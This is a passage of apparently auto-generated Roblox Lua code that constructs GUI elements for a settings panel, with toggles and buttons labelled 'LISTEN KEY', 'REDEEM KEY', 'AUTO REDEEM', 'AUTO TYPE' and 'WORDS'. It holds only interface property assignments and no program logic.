-- UICorner_251 (UICorner)
G.UICorner_251 = Instance.new("UICorner")
G.UICorner_251.Parent = G.Frame_379

-- UIStroke_14 (UIStroke)
G.UIStroke_14 = Instance.new("UIStroke")
G.UIStroke_14.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_14.Transparency = 0.30000001192092896
G.UIStroke_14.Parent = G.Frame_379

-- TextLabel_4 (TextLabel)
G.TextLabel_4 = Instance.new("TextLabel")
G.TextLabel_4.BackgroundTransparency = 1
G.TextLabel_4.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_4.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_4.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_4.Text = "LISTEN"
G.TextLabel_4.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_4.TextSize = 11
G.TextLabel_4.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_4.Parent = G.Frame_379

-- Frame_380 (Frame)
G.Frame_380 = Instance.new("Frame")
G.Frame_380.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_380.BorderSizePixel = 0
G.Frame_380.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_380.Size = UDim2.new(0, 36, 0, 18)
G.Frame_380.Parent = G.Frame_379

-- UICorner_252 (UICorner)
G.UICorner_252 = Instance.new("UICorner")
G.UICorner_252.CornerRadius = UDim.new(0, 9)
G.UICorner_252.Parent = G.Frame_380

-- Frame_381 (Frame)
G.Frame_381 = Instance.new("Frame")
G.Frame_381.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_381.BorderSizePixel = 0
G.Frame_381.Position = UDim2.new(0, 2, 0.5, -7)
G.Frame_381.Size = UDim2.new(0, 14, 0, 14)
G.Frame_381.Parent = G.Frame_380

-- UICorner_253 (UICorner)
G.UICorner_253 = Instance.new("UICorner")
G.UICorner_253.CornerRadius = UDim.new(0, 7)
G.UICorner_253.Parent = G.Frame_381

-- TextButton_9 (TextButton)
G.TextButton_9 = Instance.new("TextButton")
G.TextButton_9.BackgroundTransparency = 1
G.TextButton_9.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_9.Text = ""
G.TextButton_9.Parent = G.Frame_379

-- UIScale_18 (UIScale)
G.UIScale_18 = Instance.new("UIScale")
G.UIScale_18.Parent = G.Frame_379

-- Frame_382 (Frame)
G.Frame_382 = Instance.new("Frame")
G.Frame_382.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_382.BackgroundTransparency = 1
G.Frame_382.BorderSizePixel = 0
G.Frame_382.Size = UDim2.new(1, 0, 1, 0)
G.Frame_382.ZIndex = 4
G.Frame_382.Parent = G.Frame_379

-- UICorner_254 (UICorner)
G.UICorner_254 = Instance.new("UICorner")
G.UICorner_254.Parent = G.Frame_382

-- Frame_383 (Frame)
G.Frame_383 = Instance.new("Frame")
G.Frame_383.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_383.BackgroundTransparency = 0.10000000149011612
G.Frame_383.BorderSizePixel = 0
G.Frame_383.LayoutOrder = 5
G.Frame_383.Size = UDim2.new(1, 0, 0, 31)
G.Frame_383.Parent = G.Frame_368

-- UICorner_255 (UICorner)
G.UICorner_255 = Instance.new("UICorner")
G.UICorner_255.Parent = G.Frame_383

-- UIStroke_15 (UIStroke)
G.UIStroke_15 = Instance.new("UIStroke")
G.UIStroke_15.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_15.Transparency = 0.30000001192092896
G.UIStroke_15.Parent = G.Frame_383

-- TextLabel_5 (TextLabel)
G.TextLabel_5 = Instance.new("TextLabel")
G.TextLabel_5.BackgroundTransparency = 1
G.TextLabel_5.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_5.Size = UDim2.new(1, -100, 1, 0)
G.TextLabel_5.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_5.Text = "LISTEN KEY"
G.TextLabel_5.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_5.TextSize = 11
G.TextLabel_5.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_5.Parent = G.Frame_383

-- TextButton_10 (TextButton)
G.TextButton_10 = Instance.new("TextButton")
G.TextButton_10.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_10.BorderSizePixel = 0
G.TextButton_10.Position = UDim2.new(1, -84, 0.5, -12)
G.TextButton_10.Size = UDim2.new(0, 46, 0, 24)
G.TextButton_10.AutoButtonColor = false
G.TextButton_10.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_10.Text = "F"
G.TextButton_10.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_10.TextSize = 11
G.TextButton_10.Parent = G.Frame_383

-- UICorner_256 (UICorner)
G.UICorner_256 = Instance.new("UICorner")
G.UICorner_256.Parent = G.TextButton_10

-- UIStroke_16 (UIStroke)
G.UIStroke_16 = Instance.new("UIStroke")
G.UIStroke_16.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_16.Transparency = 0.20000000298023224
G.UIStroke_16.Parent = G.TextButton_10

-- UIScale_19 (UIScale)
G.UIScale_19 = Instance.new("UIScale")
G.UIScale_19.Parent = G.TextButton_10

-- Frame_384 (Frame)
G.Frame_384 = Instance.new("Frame")
G.Frame_384.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_384.BackgroundTransparency = 1
G.Frame_384.BorderSizePixel = 0
G.Frame_384.Size = UDim2.new(1, 0, 1, 0)
G.Frame_384.ZIndex = 4
G.Frame_384.Parent = G.TextButton_10

-- UICorner_257 (UICorner)
G.UICorner_257 = Instance.new("UICorner")
G.UICorner_257.Parent = G.Frame_384

-- TextButton_11 (TextButton)
G.TextButton_11 = Instance.new("TextButton")
G.TextButton_11.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_11.BorderSizePixel = 0
G.TextButton_11.Position = UDim2.new(1, -32, 0.5, -12)
G.TextButton_11.Size = UDim2.new(0, 24, 0, 24)
G.TextButton_11.AutoButtonColor = false
G.TextButton_11.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_11.Text = "X"
G.TextButton_11.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_11.TextSize = 12
G.TextButton_11.Parent = G.Frame_383

-- UICorner_258 (UICorner)
G.UICorner_258 = Instance.new("UICorner")
G.UICorner_258.Parent = G.TextButton_11

-- UIStroke_17 (UIStroke)
G.UIStroke_17 = Instance.new("UIStroke")
G.UIStroke_17.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_17.Transparency = 0.20000000298023224
G.UIStroke_17.Parent = G.TextButton_11

-- UIScale_20 (UIScale)
G.UIScale_20 = Instance.new("UIScale")
G.UIScale_20.Parent = G.TextButton_11

-- Frame_385 (Frame)
G.Frame_385 = Instance.new("Frame")
G.Frame_385.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_385.BackgroundTransparency = 1
G.Frame_385.BorderSizePixel = 0
G.Frame_385.Size = UDim2.new(1, 0, 1, 0)
G.Frame_385.ZIndex = 4
G.Frame_385.Parent = G.TextButton_11

-- UICorner_259 (UICorner)
G.UICorner_259 = Instance.new("UICorner")
G.UICorner_259.Parent = G.Frame_385

-- Frame_386 (Frame)
G.Frame_386 = Instance.new("Frame")
G.Frame_386.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_386.BackgroundTransparency = 0.10000000149011612
G.Frame_386.BorderSizePixel = 0
G.Frame_386.LayoutOrder = 6
G.Frame_386.Size = UDim2.new(1, 0, 0, 31)
G.Frame_386.Parent = G.Frame_368

-- UICorner_260 (UICorner)
G.UICorner_260 = Instance.new("UICorner")
G.UICorner_260.Parent = G.Frame_386

-- UIStroke_18 (UIStroke)
G.UIStroke_18 = Instance.new("UIStroke")
G.UIStroke_18.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_18.Transparency = 0.30000001192092896
G.UIStroke_18.Parent = G.Frame_386

-- TextLabel_6 (TextLabel)
G.TextLabel_6 = Instance.new("TextLabel")
G.TextLabel_6.BackgroundTransparency = 1
G.TextLabel_6.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_6.Size = UDim2.new(1, -100, 1, 0)
G.TextLabel_6.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_6.Text = "REDEEM KEY"
G.TextLabel_6.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_6.TextSize = 11
G.TextLabel_6.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_6.Parent = G.Frame_386

-- TextButton_12 (TextButton)
G.TextButton_12 = Instance.new("TextButton")
G.TextButton_12.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_12.BorderSizePixel = 0
G.TextButton_12.Position = UDim2.new(1, -84, 0.5, -12)
G.TextButton_12.Size = UDim2.new(0, 46, 0, 24)
G.TextButton_12.AutoButtonColor = false
G.TextButton_12.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_12.Text = "G"
G.TextButton_12.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_12.TextSize = 11
G.TextButton_12.Parent = G.Frame_386

-- UICorner_261 (UICorner)
G.UICorner_261 = Instance.new("UICorner")
G.UICorner_261.Parent = G.TextButton_12

-- UIStroke_19 (UIStroke)
G.UIStroke_19 = Instance.new("UIStroke")
G.UIStroke_19.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_19.Transparency = 0.20000000298023224
G.UIStroke_19.Parent = G.TextButton_12

-- UIScale_21 (UIScale)
G.UIScale_21 = Instance.new("UIScale")
G.UIScale_21.Parent = G.TextButton_12

-- Frame_387 (Frame)
G.Frame_387 = Instance.new("Frame")
G.Frame_387.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_387.BackgroundTransparency = 1
G.Frame_387.BorderSizePixel = 0
G.Frame_387.Size = UDim2.new(1, 0, 1, 0)
G.Frame_387.ZIndex = 4
G.Frame_387.Parent = G.TextButton_12

-- UICorner_262 (UICorner)
G.UICorner_262 = Instance.new("UICorner")
G.UICorner_262.Parent = G.Frame_387

-- TextButton_13 (TextButton)
G.TextButton_13 = Instance.new("TextButton")
G.TextButton_13.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_13.BorderSizePixel = 0
G.TextButton_13.Position = UDim2.new(1, -32, 0.5, -12)
G.TextButton_13.Size = UDim2.new(0, 24, 0, 24)
G.TextButton_13.AutoButtonColor = false
G.TextButton_13.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_13.Text = "X"
G.TextButton_13.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_13.TextSize = 12
G.TextButton_13.Parent = G.Frame_386

-- UICorner_263 (UICorner)
G.UICorner_263 = Instance.new("UICorner")
G.UICorner_263.Parent = G.TextButton_13

-- UIStroke_20 (UIStroke)
G.UIStroke_20 = Instance.new("UIStroke")
G.UIStroke_20.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_20.Transparency = 0.20000000298023224
G.UIStroke_20.Parent = G.TextButton_13

-- UIScale_22 (UIScale)
G.UIScale_22 = Instance.new("UIScale")
G.UIScale_22.Parent = G.TextButton_13

-- Frame_388 (Frame)
G.Frame_388 = Instance.new("Frame")
G.Frame_388.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_388.BackgroundTransparency = 1
G.Frame_388.BorderSizePixel = 0
G.Frame_388.Size = UDim2.new(1, 0, 1, 0)
G.Frame_388.ZIndex = 4
G.Frame_388.Parent = G.TextButton_13

-- UICorner_264 (UICorner)
G.UICorner_264 = Instance.new("UICorner")
G.UICorner_264.Parent = G.Frame_388

-- Frame_389 (Frame)
G.Frame_389 = Instance.new("Frame")
G.Frame_389.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_389.BackgroundTransparency = 0.10000000149011612
G.Frame_389.BorderSizePixel = 0
G.Frame_389.LayoutOrder = 7
G.Frame_389.Size = UDim2.new(1, 0, 0, 31)
G.Frame_389.Parent = G.Frame_368

-- UICorner_265 (UICorner)
G.UICorner_265 = Instance.new("UICorner")
G.UICorner_265.Parent = G.Frame_389

-- UIStroke_21 (UIStroke)
G.UIStroke_21 = Instance.new("UIStroke")
G.UIStroke_21.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_21.Transparency = 0.30000001192092896
G.UIStroke_21.Parent = G.Frame_389

-- TextLabel_7 (TextLabel)
G.TextLabel_7 = Instance.new("TextLabel")
G.TextLabel_7.BackgroundTransparency = 1
G.TextLabel_7.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_7.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_7.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_7.Text = "AUTO REDEEM"
G.TextLabel_7.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_7.TextSize = 11
G.TextLabel_7.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_7.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_7.Parent = G.Frame_389

-- Frame_390 (Frame)
G.Frame_390 = Instance.new("Frame")
G.Frame_390.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_390.BorderSizePixel = 0
G.Frame_390.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_390.Size = UDim2.new(0, 36, 0, 18)
G.Frame_390.Parent = G.Frame_389

-- UICorner_266 (UICorner)
G.UICorner_266 = Instance.new("UICorner")
G.UICorner_266.CornerRadius = UDim.new(0, 9)
G.UICorner_266.Parent = G.Frame_390

-- Frame_391 (Frame)
G.Frame_391 = Instance.new("Frame")
G.Frame_391.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_391.BorderSizePixel = 0
G.Frame_391.Position = UDim2.new(0, 20, 0.5, -7)
G.Frame_391.Size = UDim2.new(0, 14, 0, 14)
G.Frame_391.Parent = G.Frame_390

-- UICorner_267 (UICorner)
G.UICorner_267 = Instance.new("UICorner")
G.UICorner_267.CornerRadius = UDim.new(0, 7)
G.UICorner_267.Parent = G.Frame_391

-- TextButton_14 (TextButton)
G.TextButton_14 = Instance.new("TextButton")
G.TextButton_14.BackgroundTransparency = 1
G.TextButton_14.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_14.Text = ""
G.TextButton_14.Parent = G.Frame_389

-- UIScale_23 (UIScale)
G.UIScale_23 = Instance.new("UIScale")
G.UIScale_23.Parent = G.Frame_389

-- Frame_392 (Frame)
G.Frame_392 = Instance.new("Frame")
G.Frame_392.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_392.BackgroundTransparency = 1
G.Frame_392.BorderSizePixel = 0
G.Frame_392.Size = UDim2.new(1, 0, 1, 0)
G.Frame_392.ZIndex = 4
G.Frame_392.Parent = G.Frame_389

-- UICorner_268 (UICorner)
G.UICorner_268 = Instance.new("UICorner")
G.UICorner_268.Parent = G.Frame_392

-- Frame_393 (Frame)
G.Frame_393 = Instance.new("Frame")
G.Frame_393.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_393.BackgroundTransparency = 0.10000000149011612
G.Frame_393.BorderSizePixel = 0
G.Frame_393.LayoutOrder = 8
G.Frame_393.Size = UDim2.new(1, 0, 0, 31)
G.Frame_393.Parent = G.Frame_368

-- UICorner_269 (UICorner)
G.UICorner_269 = Instance.new("UICorner")
G.UICorner_269.Parent = G.Frame_393

-- UIStroke_22 (UIStroke)
G.UIStroke_22 = Instance.new("UIStroke")
G.UIStroke_22.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_22.Transparency = 0.30000001192092896
G.UIStroke_22.Parent = G.Frame_393

-- TextLabel_8 (TextLabel)
G.TextLabel_8 = Instance.new("TextLabel")
G.TextLabel_8.BackgroundTransparency = 1
G.TextLabel_8.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_8.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_8.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_8.Text = "AUTO TYPE"
G.TextLabel_8.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_8.TextSize = 11
G.TextLabel_8.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_8.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_8.Parent = G.Frame_393

-- Frame_394 (Frame)
G.Frame_394 = Instance.new("Frame")
G.Frame_394.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_394.BorderSizePixel = 0
G.Frame_394.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_394.Size = UDim2.new(0, 36, 0, 18)
G.Frame_394.Parent = G.Frame_393

-- UICorner_270 (UICorner)
G.UICorner_270 = Instance.new("UICorner")
G.UICorner_270.CornerRadius = UDim.new(0, 9)
G.UICorner_270.Parent = G.Frame_394

-- Frame_395 (Frame)
G.Frame_395 = Instance.new("Frame")
G.Frame_395.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_395.BorderSizePixel = 0
G.Frame_395.Position = UDim2.new(0, 2, 0.5, -7)
G.Frame_395.Size = UDim2.new(0, 14, 0, 14)
G.Frame_395.Parent = G.Frame_394

-- UICorner_271 (UICorner)
G.UICorner_271 = Instance.new("UICorner")
G.UICorner_271.CornerRadius = UDim.new(0, 7)
G.UICorner_271.Parent = G.Frame_395

-- TextButton_15 (TextButton)
G.TextButton_15 = Instance.new("TextButton")
G.TextButton_15.BackgroundTransparency = 1
G.TextButton_15.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_15.Text = ""
G.TextButton_15.Parent = G.Frame_393

-- UIScale_24 (UIScale)
G.UIScale_24 = Instance.new("UIScale")
G.UIScale_24.Parent = G.Frame_393

-- Frame_396 (Frame)
G.Frame_396 = Instance.new("Frame")
G.Frame_396.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_396.BackgroundTransparency = 1
G.Frame_396.BorderSizePixel = 0
G.Frame_396.Size = UDim2.new(1, 0, 1, 0)
G.Frame_396.ZIndex = 4
G.Frame_396.Parent = G.Frame_393

-- UICorner_272 (UICorner)
G.UICorner_272 = Instance.new("UICorner")
G.UICorner_272.Parent = G.Frame_396

-- Frame_397 (Frame)
G.Frame_397 = Instance.new("Frame")
G.Frame_397.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_397.BackgroundTransparency = 0.10000000149011612
G.Frame_397.BorderSizePixel = 0
G.Frame_397.LayoutOrder = 9
G.Frame_397.Size = UDim2.new(1, 0, 0, 31)
G.Frame_397.Parent = G.Frame_368

-- UICorner_273 (UICorner)
G.UICorner_273 = Instance.new("UICorner")
G.UICorner_273.Parent = G.Frame_397

-- UIStroke_23 (UIStroke)
G.UIStroke_23 = Instance.new("UIStroke")
G.UIStroke_23.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_23.Transparency = 0.30000001192092896
G.UIStroke_23.Parent = G.Frame_397

-- TextLabel_9 (TextLabel)
G.TextLabel_9 = Instance.new("TextLabel")
G.TextLabel_9.BackgroundTransparency = 1
G.TextLabel_9.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_9.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_9.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_9.Text = "MANUAL"
G.TextLabel_9.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_9.TextSize = 11
G.TextLabel_9.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_9.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_9.Parent = G.Frame_397

-- Frame_398 (Frame)
G.Frame_398 = Instance.new("Frame")
G.Frame_398.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_398.BorderSizePixel = 0
G.Frame_398.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_398.Size = UDim2.new(0, 36, 0, 18)
G.Frame_398.Parent = G.Frame_397

-- UICorner_274 (UICorner)
G.UICorner_274 = Instance.new("UICorner")
G.UICorner_274.CornerRadius = UDim.new(0, 9)
G.UICorner_274.Parent = G.Frame_398

-- Frame_399 (Frame)
G.Frame_399 = Instance.new("Frame")
G.Frame_399.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_399.BorderSizePixel = 0
G.Frame_399.Position = UDim2.new(0, 2, 0.5, -7)
G.Frame_399.Size = UDim2.new(0, 14, 0, 14)
G.Frame_399.Parent = G.Frame_398

-- UICorner_275 (UICorner)
G.UICorner_275 = Instance.new("UICorner")
G.UICorner_275.CornerRadius = UDim.new(0, 7)
G.UICorner_275.Parent = G.Frame_399

-- TextButton_16 (TextButton)
G.TextButton_16 = Instance.new("TextButton")
G.TextButton_16.BackgroundTransparency = 1
G.TextButton_16.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_16.Text = ""
G.TextButton_16.Parent = G.Frame_397

-- UIScale_25 (UIScale)
G.UIScale_25 = Instance.new("UIScale")
G.UIScale_25.Parent = G.Frame_397

-- Frame_400 (Frame)
G.Frame_400 = Instance.new("Frame")
G.Frame_400.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_400.BackgroundTransparency = 1
G.Frame_400.BorderSizePixel = 0
G.Frame_400.Size = UDim2.new(1, 0, 1, 0)
G.Frame_400.ZIndex = 4
G.Frame_400.Parent = G.Frame_397

-- UICorner_276 (UICorner)
G.UICorner_276 = Instance.new("UICorner")
G.UICorner_276.Parent = G.Frame_400

-- Frame_401 (Frame)
G.Frame_401 = Instance.new("Frame")
G.Frame_401.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_401.BackgroundTransparency = 0.10000000149011612
G.Frame_401.BorderSizePixel = 0
G.Frame_401.LayoutOrder = 11
G.Frame_401.Size = UDim2.new(1, 0, 0, 31)
G.Frame_401.Parent = G.Frame_368

-- UICorner_277 (UICorner)
G.UICorner_277 = Instance.new("UICorner")
G.UICorner_277.Parent = G.Frame_401

-- UIStroke_24 (UIStroke)
G.UIStroke_24 = Instance.new("UIStroke")
G.UIStroke_24.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_24.Transparency = 0.30000001192092896
G.UIStroke_24.Parent = G.Frame_401

-- TextLabel_10 (TextLabel)
G.TextLabel_10 = Instance.new("TextLabel")
G.TextLabel_10.BackgroundTransparency = 1
G.TextLabel_10.Position = UDim2.new(0, 11, 0, 0)
G.TextLabel_10.Size = UDim2.new(0, 56, 0, 31)
G.TextLabel_10.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_10.Text = "WORDS"
G.TextLabel_10.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_10.TextSize = 11
G.TextLabel_10.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_10.Parent = G.Frame_401

-- Frame_402 (Frame)
G.Frame_402 = Instance.new("Frame")
G.Frame_402.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.Frame_402.BorderSizePixel = 0
G.Frame_402.Position = UDim2.new(1, -177, 0.5, -11)
G.Frame_402.Size = UDim2.new(0, 168, 0, 23)
G.Frame_402.Parent = G.Frame_401

-- UICorner_278 (UICorner)
G.UICorner_278 = Instance.new("UICorner")
G.UICorner_278.CornerRadius = UDim.new(0, 7)
G.UICorner_278.Parent = G.Frame_402

-- TextButton_17 (TextButton)
G.TextButton_17 = Instance.new("TextButton")
G.TextButton_17.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.TextButton_17.BorderSizePixel = 0
G.TextButton_17.Position = UDim2.new(0, 1, 0, 1)
G.TextButton_17.Size = UDim2.new(0.25, -2, 1, -2)
G.TextButton_17.AutoButtonColor = false
G.TextButton_17.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_17.Text = "1"
G.TextButton_17.TextColor3 = Color3.fromRGB(30, 12, 4)
G.TextButton_17.TextSize = 10
G.TextButton_17.Parent = G.Frame_402

-- UICorner_279 (UICorner)
G.UICorner_279 = Instance.new("UICorner")
G.UICorner_279.CornerRadius = UDim.new(0, 6)
G.UICorner_279.Parent = G.TextButton_17

-- UIScale_26 (UIScale)
G.UIScale_26 = Instance.new("UIScale")
G.UIScale_26.Parent = G.TextButton_17

-- Frame_403 (Frame)
G.Frame_403 = Instance.new("Frame")
G.Frame_403.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_403.BackgroundTransparency = 1
G.Frame_403.BorderSizePixel = 0
G.Frame_403.Size = UDim2.new(1, 0, 1, 0)
G.Frame_403.ZIndex = 4
G.Frame_403.Parent = G.TextButton_17

-- UICorner_280 (UICorner)
G.UICorner_280 = Instance.new("UICorner")
G.UICorner_280.CornerRadius = UDim.new(0, 6)
G.UICorner_280.Parent = G.Frame_403

-- TextButton_18 (TextButton)
G.TextButton_18 = Instance.new("TextButton")
G.TextButton_18.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextButton_18.BorderSizePixel = 0
G.TextButton_18.Position = UDim2.new(0.25, 1, 0, 1)
G.TextButton_18.Size = UDim2.new(0.25, -2, 1, -2)
G.TextButton_18.AutoButtonColor = false
G.TextButton_18.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_18.Text = "2"
G.TextButton_18.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextButton_18.TextSize = 10
G.TextButton_18.Parent = G.Frame_402

-- UICorner_281 (UICorner)
G.UICorner_281 = Instance.new("UICorner")
G.UICorner_281.CornerRadius = UDim.new(0, 6)
G.UICorner_281.Parent = G.TextButton_18

-- UIScale_27 (UIScale)
G.UIScale_27 = Instance.new("UIScale")
G.UIScale_27.Parent = G.TextButton_18

-- Frame_404 (Frame)
G.Frame_404 = Instance.new("Frame")
G.Frame_404.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_404.BackgroundTransparency = 1
G.Frame_404.BorderSizePixel = 0
G.Frame_404.Size = UDim2.new(1, 0, 1, 0)
G.Frame_404.ZIndex = 4
G.Frame_404.Parent = G.TextButton_18

-- UICorner_282 (UICorner)
G.UICorner_282 = Instance.new("UICorner")
G.UICorner_282.CornerRadius = UDim.new(0, 6)
G.UICorner_282.Parent = G.Frame_404

-- TextButton_19 (TextButton)
G.TextButton_19 = Instance.new("TextButton")
G.TextButton_19.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextButton_19.BorderSizePixel = 0
G.TextButton_19.Position = UDim2.new(0.5, 1, 0, 1)
G.TextButton_19.Size = UDim2.new(0.25, -2, 1, -2)
G.TextButton_19.AutoButtonColor = false
G.TextButton_19.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_19.Text = "3"
G.TextButton_19.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextButton_19.TextSize = 10
G.TextButton_19.Parent = G.Frame_402

-- UICorner_283 (UICorner)
G.UICorner_283 = Instance.new("UICorner")
G.UICorner_283.CornerRadius = UDim.new(0, 6)
G.UICorner_283.Parent = G.TextButton_19

-- UIScale_28 (UIScale)
G.UIScale_28 = Instance.new("UIScale")
G.UIScale_28.Parent = G.TextButton_19

-- Frame_405 (Frame)
G.Frame_405 = Instance.new("Frame")
G.Frame_405.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_405.BackgroundTransparency = 1
G.Frame_405.BorderSizePixel = 0
G.Frame_405.Size = UDim2.new(1, 0, 1, 0)
G.Frame_405.ZIndex = 4
G.Frame_405.Parent = G.TextButton_19

-- UICorner_284 (UICorner)
G.UICorner_284 = Instance.new("UICorner")
G.UICorner_284.CornerRadius = UDim.new(0, 6)
G.UICorner_284.Parent = G.Frame_405

-- TextButton_20 (TextButton)
G.TextButton_20 = Instance.new("TextButton")
G.TextButton_20.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextButton_20.BorderSizePixel = 0
G.TextButton_20.Position = UDim2.new(0.75, 1, 0, 1)
G.TextButton_20.Size = UDim2.new(0.25, -2, 1, -2)
G.TextButton_20.AutoButtonColor = false
G.TextButton_20.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_20.Text = "4"
G.TextButton_20.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextButton_20.TextSize = 10
G.TextButton_20.Parent = G.Frame_402

-- UICorner_285 (UICorner)
G.UICorner_285 = Instance.new("UICorner")
G.UICorner_285.CornerRadius = UDim.new(0, 6)
G.UICorner_285.Parent = G.TextButton_20

-- UIScale_29 (UIScale)
G.UIScale_29 = Instance.new("UIScale")
G.UIScale_29.Parent = G.TextButton_20

-- Frame_406 (Frame)
G.Frame_406 = Instance.new("Frame")
G.Frame_406.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_406.BackgroundTransparency = 1
G.Frame_406.BorderSizePixel = 0
